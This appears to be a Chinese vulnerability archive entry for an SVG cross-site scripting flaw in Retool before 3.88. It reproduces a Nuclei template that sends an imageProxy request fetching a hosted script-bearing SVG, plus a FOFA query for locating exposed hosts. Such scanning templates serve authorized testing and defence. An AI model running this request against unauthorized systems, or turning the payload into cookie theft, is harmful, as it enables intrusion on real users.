---
title: 'retool-svg-xss: Retool < 3.88 - SVG Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Retool
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/retool/retool-svg-xss.yaml
biupoc_url: https://poc.biu.life/ti/K1FO7V0zxMOqZGzu0OpAgczGvw-mRf7Du-3arQcaZxcRgJeLe_lP1g3ijqNDJX7ODHz37wwC7x-Ry8W1BOdhvGF97bmMEk-ESx22Ug
references:
- https://s4e.io/tools/retool-cross-site-scripting
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.2
- https://docs.retool.com/releases/edge/all
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2023/CVE-2023-1496.yaml
- https://github.com/projectdiscovery/nuclei-templates
---

# retool-svg-xss: Retool < 3.88 - SVG Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/K1FO7V0zxMOqZGzu0OpAgczGvw-mRf7Du-3arQcaZxcRgJeLe_lP1g3ijqNDJX7ODHz37wwC7x-Ry8W1BOdhvGF97bmMEk-ESx22Ug) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Retool
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

This template checks for SVG Cross-Site Scripting(XSS) vulnerability via the Image Proxy URL parameter in Retool.

## PoC

```yaml
id: retool-svg-xss

info:
  name: Retool < 3.88 - SVG Cross-Site Scripting
  author: iamnoooob,iamnoooob,pdresearch
  severity: high
  description: |
    This template checks for SVG Cross-Site Scripting(XSS) vulnerability via the Image Proxy URL parameter in Retool.
  reference:
    - https://docs.retool.com/releases/edge/3.88#:~:text=Fixed%20an%20SVG%20XSS%20vulnerability%20by%20adding%20a%20CSP.%20(%2349381)
  classification:
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="x-retool"
  tags: retool,xss,vuln

http:
  - raw:
      - |
        GET /api/imageProxy?url=https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/refs/heads/main/helpers/payloads/retool-xss.svg HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "alert(document.domain);"
          - "<?xml version"
          - '<script type="text/javascript">'
        condition: and

      - type: word
        part: header
        words:
          - "Content-Security-Policy: default-src 'none';"
        negative: true

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100c47160445153a1e7e517d5b352149fac6becbf8be85c39c5e89d3a0042c5c658022100e22f6ed99a17f33d892f4ea4206187b9a7c4ba029af438ee4acfd58cadcf5587:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_retool-svg-xss-retool-3-88-svg-cross-site-scripting.yaml`](../../pocs/2025/2025_retool-svg-xss-retool-3-88-svg-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/retool/retool-svg-xss.yaml
- https://s4e.io/tools/retool-cross-site-scripting
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.2
- https://docs.retool.com/releases/edge/all
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2023/CVE-2023-1496.yaml
- https://github.com/projectdiscovery/nuclei-templates
